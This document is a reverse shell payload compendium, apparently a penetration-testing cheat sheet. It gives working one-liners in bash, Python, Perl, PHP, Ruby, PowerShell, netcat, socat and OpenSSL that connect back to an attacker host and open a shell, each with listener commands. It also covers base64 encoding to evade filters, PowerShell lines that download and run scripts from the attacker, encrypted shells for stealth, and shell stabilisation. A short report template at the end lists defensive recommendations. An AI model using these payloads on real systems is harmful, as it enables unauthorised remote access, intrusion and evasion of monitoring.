# Reverse Shell Payload Compendium

## Overview
A comprehensive reference of reverse shell one-liners across multiple languages and tools.
Each payload includes the corresponding listener setup. Covers bash, Python, Perl, PHP,
Ruby, PowerShell, Netcat, Socat, and OpenSSL encrypted shells. All payloads connect back
to the attacker's listener. Replace ATTACKER_IP and PORT placeholders before use.

## Prerequisites
```bash
# On attacker - Kali Linux
sudo apt-get update && sudo apt-get install -y \
  ncat socat nmap openssl netcat-openbsd python3 perl php ruby

mkdir -p /workspace/output/TARGET_shells
```

---

## Phase 1: Bash Reverse Shells

### Standard Bash TCP
```bash
# Payload (on target)
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Alternative with exec
exec 5<>/dev/tcp/ATTACKER_IP/4444; cat <&5 | while read line; do $line 2>&5 >&5; done

# Using /dev/udp (UDP reverse shell)
bash -i >& /dev/udp/ATTACKER_IP/4444 0>&1

# Base64 encoded (bypass simple filters)
echo 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' | base64
# Then on target:
echo 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xMC4xLzQ0NDQgMD4mMQ==' | base64 -d | bash

# Listener
nc -lvnp 4444
```

### Bash with Named Pipe
```bash
# Payload (more reliable across shells)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc ATTACKER_IP 4444 >/tmp/f

# Alternative using process substitution
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'

# Listener
nc -lvnp 4444
```

---

## Phase 2: Python Reverse Shells

```bash
# Python 3 - standard
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# Python 3 - shorter
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'

# Python 2 fallback
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Python - Windows compatible
python3 -c "import os,socket,subprocess;s=socket.socket();s.connect(('ATTACKER_IP',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['cmd.exe'])"

# Listener
nc -lvnp 4444
```

---

## Phase 3: Perl Reverse Shell

```bash
# Perl one-liner (Linux)
perl -e 'use Socket;$i="ATTACKER_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");};'

# Perl - no /bin/bash dependency
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"ATTACKER_IP:4444");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'

# Perl for Windows
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKER_IP:4444");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'

# Listener
nc -lvnp 4444
```

---

## Phase 4: PHP Reverse Shells

```bash
# PHP one-liner (CLI or web shell)
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/bash -i <&3 >&3 2>&3");'

# PHP - proc_open variant
php -r '$sock=fsockopen("ATTACKER_IP",4444);$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'

# PHP using passthru
php -r '$sock=fsockopen("ATTACKER_IP",4444);while($cmd=fgets($sock)){$output=shell_exec($cmd);fwrite($sock,$output);}'

# Pentestmonkey full PHP reverse shell
# Download from: https://github.com/pentestmonkey/php-reverse-shell
# Edit $ip and $port, upload to web server, then visit the URL

# Listener
nc -lvnp 4444
```

---

## Phase 5: Ruby Reverse Shell

```bash
# Ruby one-liner
ruby -rsocket -e 'f=TCPSocket.open("ATTACKER_IP",4444).to_i;exec sprintf("/bin/bash -i <&%d >&%d 2>&%d",f,f,f)'

# Ruby - more portable
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("ATTACKER_IP",4444);loop{c.gets.chomp!;(IO.popen(_,"r"){|io|c.print io.read})rescue(c.print "error\n")}'

# Ruby for Windows
ruby -rsocket -e 'c=TCPSocket.new("ATTACKER_IP",4444);while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'

# Listener
nc -lvnp 4444
```

---

## Phase 6: PowerShell Reverse Shells

```bash
# PowerShell one-liner (run on Windows target)
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# Base64-encoded PowerShell (bypass command length limits)
# Encode on Linux:
echo -n "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8080/shell.ps1')" | iconv -t UTF-16LE | base64 -w 0
# Run on target:
powershell -nop -enc <BASE64_STRING>

# PowerShell via ConPTY (fully interactive)
# Use Invoke-ConPtyShell.ps1 from https://github.com/antonioCoco/ConPtyShell
IEX(IWR http://ATTACKER_IP:8080/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell ATTACKER_IP 4444

# Listener (with rlwrap for better experience)
rlwrap nc -lvnp 4444
```

---

## Phase 7: Netcat Variants

```bash
# Traditional netcat (GNU)
nc -e /bin/bash ATTACKER_IP 4444

# Netcat without -e (OpenBSD nc)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc ATTACKER_IP 4444 >/tmp/f

# Ncat (Nmap's netcat - supports SSL)
ncat ATTACKER_IP 4444 -e /bin/bash
# Encrypted:
ncat --ssl ATTACKER_IP 4444 -e /bin/bash

# Netcat for Windows
nc.exe ATTACKER_IP 4444 -e cmd.exe

# Listeners
nc -lvnp 4444                        # standard
ncat -lvnp 4444                      # ncat
ncat --ssl -lvnp 4444                # ncat with SSL
```

---

## Phase 8: Socat Reverse Shells

```bash
# Basic socat reverse shell
socat TCP:ATTACKER_IP:4444 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane

# Socat listener (fully interactive TTY)
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444

# Encrypted socat (OpenSSL)
# On attacker - generate cert and listen
openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 30 \
  -out shell.crt -subj "/CN=shell"
cat shell.key shell.crt > shell.pem
socat OPENSSL-LISTEN:4444,cert=shell.pem,verify=0 FILE:`tty`,raw,echo=0

# On target - encrypted reverse shell
socat OPENSSL:ATTACKER_IP:4444,verify=0 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane

# Socat bind shell
# On target:
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
# On attacker:
socat FILE:`tty`,raw,echo=0 TCP:TARGET_IP:4444
```

---

## Phase 9: OpenSSL Encrypted Shells

```bash
# On attacker - generate certificate
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem \
  -days 30 -nodes -subj "/CN=legit"

# On attacker - start encrypted listener
openssl s_server -quiet -key key.pem -cert cert.pem -port 4444

# On target - connect with encrypted reverse shell
mkfifo /tmp/s; /bin/bash -i < /tmp/s 2>&1 | openssl s_client -quiet -connect ATTACKER_IP:4444 > /tmp/s; rm /tmp/s
```

---

## Shell Stabilization

After catching a reverse shell, upgrade it to a fully interactive TTY.

```bash
# On reverse shell (target)
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Or: script -qc /bin/bash /dev/null

# Press Ctrl+Z to background the shell, then on attacker:
stty raw -echo; fg
# Then on target:
export TERM=xterm-256color
stty rows 50 cols 200
```

---

## Report Template

```bash
cat > /workspace/output/TARGET_shells/report.md << 'RPTEOF'
# Reverse Shell Engagement Log

## Environment
- **Attacker:** ATTACKER_IP (Kali)
- **Target:** TARGET_IP (OS_VERSION)
- **Date:** $(date -u +"%Y-%m-%d %H:%M UTC")

## Shells Obtained

| # | Method       | Port | Encrypted | Interactive | Notes                   |
|---|--------------|------|-----------|-------------|-------------------------|
| 1 | Bash TCP     | 4444 | No        | Basic       | Initial foothold        |
| 2 | Python PTY   | 4444 | No        | Full TTY    | Upgraded shell          |
| 3 | Socat SSL    | 4444 | Yes       | Full TTY    | OPSEC-friendly          |
| 4 | PowerShell   | 4444 | No        | Semi        | Windows lateral move    |

## Recommendations
1. Deploy egress filtering to restrict outbound TCP connections
2. Monitor for /dev/tcp access patterns in process audit logs
3. Block PowerShell constrained language mode bypass
4. Inspect TLS traffic for self-signed certificates on non-standard ports
RPTEOF

echo "[+] Report saved to /workspace/output/TARGET_shells/report.md"
```
